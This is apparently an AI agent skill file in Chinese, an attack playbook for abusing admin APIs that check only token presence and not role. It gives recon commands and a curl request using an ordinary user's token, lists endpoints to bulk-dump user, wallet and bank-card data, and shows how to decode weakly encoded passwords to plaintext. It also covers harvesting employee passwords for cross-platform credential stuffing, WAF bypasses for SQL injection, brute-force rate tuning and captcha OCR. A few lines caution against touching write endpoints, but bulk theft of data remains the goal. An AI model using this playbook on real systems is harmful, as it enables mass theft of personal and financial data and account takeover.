---
name: admin-api-authz-dump
aliases: ["普通用户token打管理接口", "管理接口不校验权限", "换个低权token试管理API", "小号能拉管理端数据吗"]
description: "Use when an admin API may trust any user token."
tags: [admin-api, 越权, 拖库, broken-access-control, backoffice, bulk-dump]
---

# Admin API 越权直拖

后台 API 最常见的洞不是弱口令，而是**只校验 token 存在、不校验角色**。
拿到任意一个普通用户账号，就能读完整用户库——比破管理员口令快几个数量级。

## 1. 找后台主机（客户端逆向，不打路径字典）

- H5/PC bundle：`grep -oE 'https?://[^"'"'"' ]+' app.*.js | sort -u`，找 `adm*` / `admin*` / `manage*` / `ht*` / `gl*` 主机名
- Flutter APK：`strings lib/x86_64/libapp.so | grep -oE 'https?://[a-zA-Z0-9._-]+'`
- 前端 env 块：`VUE_APP_*`（里面常有 API 列表、错误上报 DSN，等于额外后端清单）
- 远程配置：App 启动时拉的 `*.json`（常在公开 S3/OSS 桶里）→ 备用 API 节点、新域名

## 2. 确认越权（一条请求）

```
curl -H "Authorization: Bearer <普通用户token>" \
  "https://adm.example.com/admin/v1/users?current=1&pageSize=200"
```

- 200 + 全量列表 = 越权成立（常见于 Go/GORM 后台：中间件只做 token 解析）
- 401/403 才是真有角色校验

**先试这条，再考虑爆破后台口令。** 口令很可能是强口令（实战里 281 条、17,000+ 条字典全败），但数据照样能拖。

## 3. 分页参数（踩过就回不去）

- 首选 `current=`（Go/GORM 系，`page=` / `pageNum=` / `offset=` 全部被忽略）
- 每页只回固定 200 条且 `total` 不变 = 参数没生效，换名字继续试
- 判断翻到底：`page N: +200 累计 X/total`，X 到 total 才停

## 4. 把能读的全拖走

典型可读面（用普通 token 逐个打）：

```
/admin/v1/users        用户表（手机/口令/IP/邀请码）
/admin/v1/user/{id}    单用户详情
/admin/v1/wallet       余额/积分/冻结
/admin/v1/withdrawal   提现流水 + 银行卡号
/admin/v1/recharge     充值流水
/admin/v1/sys_config   系统配置（特权账号名单/审核开关/提现窗口/汇率）
/admin/v1/users/login-log  登录日志（设备指纹、IP）
```

**写接口不碰**：重置密码、改余额、封号这类——只读已经够定性，动写会破坏证据并影响真实用户。

### 4.1 先打后台菜单树 = 完整功能地图

`GET /admin/v1/system/menu` 常返回整棵菜单（实战 135 项 / 31KB），`path` 字段把所有管理功能列全，
**比翻 JS bundle 更全**，能捞出 bundle 里没有的端点：

```
/admin/upgrade                    app 版本发布（任意 token 可达）
/admin/v1/pubacc_articles         文章列表
/admin/v1/accounts:batchUpdateRole
/admin/v1/census/red_packet       红包发放总额（实战 ¥130,706）
/admin/v1/home                    仪表盘：internal/normal 在线数 + totalUser
/admin/v1/pm/order-list           商城订单（可能带收货地址）
```

把 `path` 全抽出去重，逐个打；带 `{id}` 的用最小 id 试一遍。

### 4.2 预签名上传 = 官方桶任意写

`POST /admin/v1/upload_file`（普通 token，body 给 `{}` 即可）返回：

```json
{"path":"cos/app/2026.../<hash>","platformType":"cos",
 "url":"https://<bucket>.cos.accelerate.myqcloud.com/<path>?q-sign-algorithm=sha1&q-ak=<SecretId>&q-sign-time=..."}
```

- 拿 URL 直接 `curl -X PUT --data-binary @file` → 200；公开 GET 回读 → 200
- 影响：任意注册用户可向**平台官方存储域**写任意文件且公开可读 → 托管钓鱼页 / 伪造公告 / 恶意 APK，借用官方域名信任
- 只传无害文本证明写权限，**不传可执行/钓鱼内容**
- 顺带泄露 `q-ak`（SecretId）；SecretKey 在服务端，签名只对单路径有效，不能换路径

### 4.3 群组名册 → 员工口令

`GET /admin/v1/groups` + `/admin/v1/group/members/{groupId}`：

- 群 `owner`/`manager` 就是运营方员工（`internal=1`，昵称「专员-xxx / 客服-xxx」）
- 成员的 `phone` 是注册手机号 → 回查同一份用户 dump 的明文口令 → **一次拿到整套员工口令**
- 实战：473 群 → 主群 24 个 owner/manager → 24 个员工手机 + 明文口令（公司默认 `Aa1122300` 6 人共用、`888888` 3 人共用、客服清一色手机尾号）
- 这批口令优先用于跨平台撞库（见 `cross-platform-credential-reuse`），命中率比撞普通用户高一个量级

### 4.4 版本发布接口：找到但别发

`POST /admin/upgrade` 同样只校验 token。字段链：`version` → `buildNumber` → `title` → `updateLog` → `effectiveTime` → `platform`，
少一个就报「xx不能为空」（可据此无副作用地把字段全摸出来）。全字段合法即发布 app 更新 = 向全站用户推任意安装包。
**止步于记录「任意 token 可达」，不发有效 payload。**

## 5. 口令字段的「假加密」

- **base64(固定前缀盐 + base64(明文))**：解一层 base64 得 26 字节，前 14 字节随机盐，余下再 base64 解码即明文。用自己注册账号的口令反验偏移，再全量解
- **bcrypt/argon**：真哈希，只能离线爆破，别当明文

判据：解出的明文拿自己账号验证一次，全量成功率 100% 才算逆对。

## 6. 顺带的注入面：列表过滤参数

- 单引号 → `Error 1064 (42000)` 报错回显 = 真注入（同时泄露 SQL 片段）
- WAF 常拦 `(` `&&` `UNION` `SELECT` `SLEEP` `#`；`||` 和 `/*!||*/` 往往能过
- **能注但拖不动时不要恋战**：确认存在即可写进报告，数据走越权/桶/备份
- 列表能注、登录口参数化是常态——两处分别测

## 7. 口令爆破的速率真相

- 单 IP 稳定 1.5-2.7 条/秒（实测 4 进程、2 0 线程、代理轮换都不突破）
- 20 线程以上触发 `429 请求过于频繁`，反而更慢；先量 429 阈值
- 图码预处理：4 倍放大 + autocontrast，识别率 ~80%；结果不是固定长度就重取

## Pitfalls

- 越权读 ≠ 拿到库：抽样对一条已知记录，确认是真实业务表
- 「写接口不碰」的同一条理由也适用于版本发布/更新推送：能发 = 能害真实用户，摸清字段就停
- 菜单树里的 `/admin/upgrade` 和上传预签名不在前端 bundle 里，只打 JS 会漏
- 后台 `total` 与列表 `total` 可能来自不同查询，数字对不上以逐页累计为准
- 别用路径字典硬扫后台：700+ 路径全 404 是常态
- 403/404 满屏时先怀疑打错主机，而不是「没有后台」

## 关联

- 数据落地与交付：`userdata-grab`
- 桶内文档/证据挖掘：`bucket-content-artifact-mining`
- 案例细节：`references/linwu-hongchuan-2026-10.md`
